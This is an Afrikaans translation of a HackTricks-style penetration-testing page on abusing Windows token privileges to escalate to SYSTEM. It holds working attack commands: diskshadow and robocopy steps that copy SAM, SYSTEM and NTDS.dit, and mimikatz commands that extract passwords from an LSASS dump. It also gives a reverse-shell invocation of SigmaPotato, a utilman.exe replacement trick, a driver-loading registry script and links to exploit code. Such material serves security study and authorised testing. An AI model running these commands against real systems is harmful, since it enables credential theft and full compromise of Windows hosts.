# <span class="translation-source-anchor" id="abusing-tokens"></span>Misbruik van tokens

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>Tekens

As jy **nie weet wat Windows-toegangstokens is nie** , lees hierdie bladsy voordat jy voortgaan:


{{#ref}}
access-tokens.md
{{#endref}}

**Jy kan dalk jou voorregte verhoog deur tokens wat jy reeds het, te misbruik.**

### SeImpersonatePrivilege

Hierdie voorreg laat ’n proses toe om ’n token na te boots (maar nie te skep nie) wanneer dit ’n handvatsel na daardie token kan verkry. ’n Bevoorregte token kan van ’n Windows-diens (DCOM) verkry word deur dit te dwing om NTLM-verifikasie teen ’n uitbuiting uit te voer, wat dit daarna moontlik maak om ’n proses met SYSTEM-voorregte uit te voer.<sup>[[2]](#references)</sup> Hierdie primitief kan uitgebuit word met nutsgoed soos [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (waarvoor WinRM gedeaktiveer moet wees), [SweetPotato](https://github.com/CCob/SweetPotato) en [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

’n Webtoepassing wat slegs op die terugvoerlus luister, kan ’n afsonderlike leidraad vir gedwonge verifikasie wees as ’n plaaslike gebruiker toegang kan kry tot ’n geverifieerde eindpunt wat ’n versoek na ’n URL wat deur die oproeper gekies is, onder ’n meer bevoorregte identiteit rig. Gaan die eindpunt se magtiging en URL-beperkings na, asook die uitgaande kliënt se werklike identiteit en verifikasiegedrag, en of daardie kliënt ’n luisteraar kan bereik wat deur die gebruiker met minder voorregte beheer word. ’n Geaktiveerde `SeImpersonatePrivilege`, ’n IIS-luisteraar of ’n URL-ophaalparameter alleen bewys nie dat daar ’n bevoorregte token of ’n pad na voorregteverhoging is nie. Hou hierdie ondersoek passief; moenie versoeke vir gedwonge verifikasie stuur tydens verkenning nie. Sien Microsoft se dokumentasie oor [kliëntnabootsing](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) en [IIS-toepassingspoel-identiteit](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Moderne notas vir operateurs:

- **JuicyPotato is verouderd**: op Windows 10 1809+/Server 2019+ verkies **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, of **PrintSpoofer** , afhangend van watter RPC/COM-koppelvlak steeds bereikbaar is.
- As jy ’n diens gekompromitteer het wat as **`LOCAL SERVICE`** of **`NETWORK SERVICE`** loop, en `whoami /priv` ’n **gefiltreerde token** sonder `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege` toon, herstel eers die rekening se **standaardvoorregtestel** (byvoorbeeld met **FullPowers**) en probeer daarna weer die Potato-familie.<sup>[[3]](#references)</sup>
- Sommige nuwer vurke is makliker vir operateurs om te gebruik as die oorspronklike nutsgoed. **SigmaPotato** voeg byvoorbeeld refleksie/uitvoering in geheue en ondersteuning vir moderne Windows by, terwyl **PrintNotifyPotato** die PrintNotify COM-diens misbruik en dikwels nuttig is wanneer die klassieke Spooler-pad gedeaktiveer is.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Dit stem baie ooreen met **SeImpersonatePrivilege**; dit gebruik **dieselfde metode** om ’n bevoorregte token te verkry.\
Hierdie voorreg laat jou dan toe om **’n primêre token toe te wys** aan ’n nuwe/opgeskorte proses. Met die bevoorregte nabootsingstoken kan jy ’n primêre token aflei (DuplicateTokenEx).\
Met die token kan jy ’n **nuwe proses** met 'CreateProcessAsUser' skep, of ’n opgeskorte proses skep en die **token instel** (oor die algemeen kan jy nie die primêre token van ’n lopende proses wysig nie).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

As jy hierdie token geaktiveer het, kan jy **KERB_S4U_LOGON** gebruik om ’n **nabootsingstoken** vir enige ander gebruiker te kry sonder om die aanmeldbesonderhede te ken, ’n **willekeurige groep** (admins) by die token voeg, die **integriteitsvlak** van die token op „**medium**“ stel en hierdie token aan die **huidige draad** toewys (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Hierdie voorreg laat die stelsel toe om **leestoegang toe te staan** tot enige lêer (beperk tot leesbewerkings). Dit word gebruik om **die wagwoord-hashes van plaaslike Administrateur** -rekeninge uit die register te lees. Daarna kan nutsmiddels soos „**psexec**“ of „**wmiexec**“ met die hash gebruik word (die Pass-the-Hash-tegniek). Hierdie tegniek misluk egter in twee gevalle: wanneer die Plaaslike Administrateur-rekening gedeaktiveer is, of wanneer ’n beleid administratiewe regte verwyder van Plaaslike Administrateurs wat op afstand koppel.<sup>[[2]](#references)</sup>\
In die praktyk is die betroubaarste ingeboude werkvloei gewoonlik **VSS + `robocopy /b`**: skep/stel ’n skadu-kopie beskikbaar en kopieer dan `SAM`/`SYSTEM` of `NTDS.dit` in **rugsteunmodus**, wat die lêer-ACL’s omseil.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Jy kan **hierdie voorreg misbruik** deur:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- **IppSec** te volg by [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- Of soos verduidelik in die afdeling **voorregte verhoog met Backup Operators** van:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Hierdie voorreg verleen **skryftoegang** tot enige stelsellêer, ongeag die lêer se toegangsbeheerlys (ACL). Dit bied talle moontlikhede vir voorregteverhoging, insluitend die vermoë om **dienste te wysig**, DLL-kaping uit te voer en **ontfouters** via Image File Execution Options in te stel, onder verskeie ander tegnieke.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege is ’n kragtige toestemming, veral nuttig wanneer ’n gebruiker tokens kan naboots, maar ook wanneer SeImpersonatePrivilege ontbreek. Hierdie vermoë berus op die moontlikheid om ’n token na te boots wat dieselfde gebruiker verteenwoordig en waarvan die integriteitsvlak nie hoër is as dié van die huidige proses nie.<sup>[[2]](#references)</sup>

**Sleutelpunte:**

- **Nabootsing sonder SeImpersonatePrivilege:** Dit is moontlik om SeCreateTokenPrivilege vir EoP te benut deur onder spesifieke omstandighede tokens na te boots.
- **Voorwaardes vir tokennabootsing:** Suksesvolle nabootsing vereis dat die teikentoken aan dieselfde gebruiker behoort en ’n integriteitsvlak het wat gelyk aan of laer is as die integriteitsvlak van die proses wat die nabootsing probeer.
- **Skep en wysig van nabootsingstokens:** Gebruikers kan ’n nabootsingstoken skep en dit uitbrei deur ’n bevoorregte groep se SID (sekuriteitsidentifiseerder) by te voeg.

### SeLoadDriverPrivilege

Hierdie voorreg laat ’n proses toe om **toestelaandrywers te laai en te ontlaai** deur ’n registerinskrywing met spesifieke `ImagePath`- en `Type`-waardes te skep. Aangesien direkte skryftoegang tot `HKLM` (HKEY_LOCAL_MACHINE) beperk is, kan `HKCU` (HKEY_CURRENT_USER) eerder gebruik word. ’n Spesifieke pad is egter nodig om die `HKCU`-inskrywing vir die kern as ’n drywerkonfigurasie herkenbaar te maak.<sup>[[2]](#references)</sup>

Moderne offensiewe gebruik behels gewoonlik **BYOVD** (bring jou eie kwesbare drywer): laai ’n **ondertekende maar kwesbare** kerndrywer en gebruik dan sy IOCTL’s om beskermings te deaktiveer of oor te gaan na kerng kode-uitvoering. Hou in gedagte dat op onlangse Windows 11-/Server-bouweergawes die **Microsoft-lys van geblokkeerde kwesbare drywers** en/of **HVCI/Geheue-integriteit** dikwels ouer openbare aanvalskettings breek, dus is die klassieke `szkg64.sys`-agtige voorbeelde nie meer altyd betroubaar nie.

Hierdie pad is `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, waar `<RID>` die relatiewe identifiseerder van die huidige gebruiker is. Binne `HKCU` moet hierdie hele pad geskep word, en twee waardes moet ingestel word:<sup>[[2]](#references)</sup>

- `ImagePath`, wat die pad na die binêre lêer is wat uitgevoer moet word
- `Type`, met die waarde `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Stappe om te volg:**

1. Gebruik `HKCU` in plaas van `HKLM` weens beperkte skryftoegang.
2. Skep die pad `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` binne `HKCU`, waar `<RID>` die huidige gebruiker se relatiewe identifiseerder voorstel.
3. Stel `ImagePath` op die binêre lêer se uitvoeringspad.
4. Stel `Type` op `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Meer maniere om hierdie voorreg te misbruik by [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Dit is soortgelyk aan **SeRestorePrivilege**. Die primêre funksie daarvan laat ’n proses toe om **eienaarskap van ’n objek te aanvaar**, waardeur die vereiste vir uitdruklike diskresionêre toegang omseil word deur WRITE_OWNER-toegangsregte te verskaf. Die proses behels dat eers eienaarskap van die bedoelde registersleutel verkry word om dit te kan skryf, waarna die DACL gewysig word om skryfbewerkings moontlik te maak.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Hierdie voorreg laat toe dat **ander prosesse ontfout word**, insluitend om geheue te lees en te skryf. Met hierdie voorreg kan verskeie strategieë vir geheue-inspuiting gebruik word wat die meeste antivirus- en gasheer-inbraakvoorkomingsoplossings kan ontduik.<sup>[[2]](#references)</sup>

Onthou dat `SeDebugPrivilege` op moderne Windows gewoonlik genoeg is om **nie-beskermde SYSTEM-prosesse** oop te maak en hul tokens te dupliseer, maar dit **waarborg nie** dat jy toegang tot **LSASS** kan kry nie. As **RunAsPPL / LSA-beskerming** geaktiveer is, kan nie-beskermde prosesse nie uit LSASS lees of kode daarin inspuit nie, selfs al is `SeDebugPrivilege` teenwoordig. Steel in daardie geval ’n token van ’n ander nie-PPL SYSTEM-proses, of kombineer dit met ’n PPL-omseiling/BYOVD, eerder as om te aanvaar dat `procdump` sal werk. Vir ’n volledige voorbeeld van tokenkopiëring met `SeDebugPrivilege` + `SeImpersonatePrivilege`, kyk na [hierdie bladsy](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Geheue stort

Jy kan [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) uit die [SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) gebruik om **die geheue van ’n proses vas te lê**. Spesifiek kan dit van toepassing wees op die **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** -proses, wat verantwoordelik is vir die berging van gebruikersbewyse nadat ’n gebruiker suksesvol by ’n stelsel aangemeld het.

Jy kan hierdie storting dan in mimikatz laai om wagwoorde te verkry:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

’n Voorheen gestoorde, leesbare LSASS-storting kan beskikbaar wees sonder dat die huidige rekening toestemming het om die lewendige, beskermde proses vas te lê. Beskou ’n stortingslêer of ’n argief met ’n soortgelyke naam slegs as ’n leidraad: verifieer toegang en inhoud, en bepaal dan of enige herwonne geloofsbrief nog geldig is en ’n konteks met hoër voorregte verleen. Lêername alleen bewys nie dat ’n argief ’n storting bevat of dat die geloofsbriewe herbruikbaar is nie.

#### RCE

As jy ’n `NT SYSTEM`-dop wil kry, kan jy die volgende gebruik:

- [**SeDebugPrivilege-uitbuiting (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilege-PoC (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (PowerShell-skrip)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Hierdie reg (Voer volumebestuurstake uit) kan bevoorregte volume-bewerkings moontlik maak, maar waarborg nie op sigself ’n leesbare rou-volume-handvatsel of arbitrêre lêertoegang nie. Toestel-ACL’s, tokenstatus, Windows-weergawe en die aangevraagde bewerking is steeds van belang. ’n Toegelate volumebeheerbewerking kan eerder lêerstelsel-ACL’s verander; dit is ’n muterende aksie wat moontlik die hele volume raak. Op ’n CA-gasheer vereis sertifikaatmisbruik ook toegang tot bruikbare privaat-sleutelmateriaal, en EFS-beskermde lêers vereis steeds ’n gemagtigde dekripsie- of herstelsleutel. Sien die gedetailleerde voorvereistes hieronder.<sup>[[5]](#references)</sup>

Sien gedetailleerde tegnieke en versagtingsmaatreëls:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Gaan voorregte na

```
whoami /priv
```

Die **tokens wat as Disabled verskyn** , kan gewoonlik geaktiveer word, dus kan jy dikwels beide _Enabled_ - en _Disabled_ -voorregte misbruik.

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Aktiveer al die tokens

As jy gedeaktiveerde voorregte het, kan jy die skrip [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) gebruik om al die tokens te aktiveer:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

Of die **skrip** wat in hierdie [**plasing**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/) ingebed is.

## <span class="translation-source-anchor" id="table"></span>Tabel

Volledige cheatsheet vir token-voorregte by [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); die opsomming hieronder lys slegs direkte maniere om die voorreg uit te buit om ’n administrateursessie te verkry of sensitiewe lêers te lees.<sup>[[1]](#references)</sup>

| Voorreg                  | Impak      | Nutsprogram                    | Uitvoeringspad                                                                                                                                                                                                                                                                                                                                     | Opmerkings                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrateur**_ | Derdeparty-nutsding          | _“Dit sal ’n gebruiker in staat stel om tokens na te boots en voorregte tot NT SYSTEM te verhoog deur nutsmiddels soos potato.exe, rottenpotato.exe en juicypotato.exe te gebruik.”_                                                                                                                                                                                                      | Dankie [Aurélien Chalot](https://twitter.com/Defte_) vir die opdatering. Ek sal dit binnekort probeer herformuleer sodat dit meer soos ’n resep lees.                                                                                                                                                                                         |
| **`SeBackup`**             | **Bedreiging**  | _**Ingeboude opdragte**_ | Lees sensitiewe lêers met `robocopy /b` of toegewyde kopieernutsmiddels wat SeBackup ondersteun.                                                                                                                                                                                                                                                                 | <p>- Ideaal vir `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` en soms `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` is handig, maar toegewyde SeBackup-cmdlets/API’s is dikwels buigsaamder vir geslote/oop lêers.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrateur**_ | Derdeparty-nutsding          | Skep ’n arbitrêre token met plaaslike administrateurregte met `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrateur**_ | **PowerShell**          | Dupliseer ’n **nie-PPL** -SYSTEM-token of stort geheue vanaf ’n nie-beskermde proses.                                                                                                                                                                                                                                                                 | <p>Die storting van LSASS word gewoonlik geblokkeer as RunAsPPL/LSA-beskerming geaktiveer is.</p><p>Die skrip is te vinde by [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrateur**_ | Derdeparty-nutsding          | Gebruik die **Potato-familie** / nabootsing via benoemde pype om SYSTEM te begin (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, ens.).                                                                                                                                                                                    | <p>Mees prakties vanuit diensrekeninge soos IIS APPPOOL, MSSQL, geskeduleerde take, of enige konteks wat reeds `SeImpersonatePrivilege` besit.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Admin**_ | Derdepartyhulpmiddel          | <p>1. Laai ’n ondertekende maar kwesbare kerneldrywer (BYOVD)<br>2. Gebruik die drywer se IOCTL’s om kern-R/W te verkry, sekuriteitsnutsmiddels te deaktiveer, of na SYSTEM te eskaleer<br><br>Alternatiewelik kan die reg gebruik word om sekuriteitsverwante drywers met die ingeboude `fltMC`-opdrag af te laai, bv. `fltMC sysmondrv`</p>                     | <p>Ouer openbare drywers soos `szkg64.sys` word toenemend op moderne Windows deur die kwesbare-drywer-blokkeerlys / HVCI geblokkeer.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Admin**_ | **PowerShell**          | <p>1. Begin PowerShell/ISE met die SeRestore-reg teenwoordig.<br>2. Aktiveer die reg met <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Hernoem utilman.exe na utilman.old<br>4. Hernoem cmd.exe na utilman.exe<br>5. Sluit die konsole en druk Win+U</p> | <p>Sommige AV-sagteware kan die aanval opspoor.</p><p>’n Alternatiewe metode berus op die vervanging van diensbinaries wat in "Program Files" gestoor is, met dieselfde reg</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Admin**_ | _**Ingeboude opdragte**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Hernoem cmd.exe na utilman.exe<br>4. Sluit die konsole en druk Win+U</p>                                                                                                                                       | <p>Sommige AV-sagteware kan die aanval opspoor.</p><p>’n Alternatiewe metode berus op die vervanging van diensbinaries wat in "Program Files" gestoor is, met dieselfde reg.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Admin**_ | Derdepartyhulpmiddel          | <p>Manipuleer tekens sodat dit plaaslike adminregte insluit. SeImpersonate kan vereis word.</p><p>Moet nog geverifieer word.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [gtworek/Priv2Admin - ontginningspaaie van Windows-regte na admin](https://github.com/gtworek/Priv2Admin)
- [2] [Misbruik van tokenregte vir LPE](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Gee my my regte terug! asseblief?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b`-rugsteunmodus omseil lêer-/vouertoegangsbeheerlyste)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Voer volumebestuurstake uit (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA-sleuteluitvoer → Golden Certificate)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
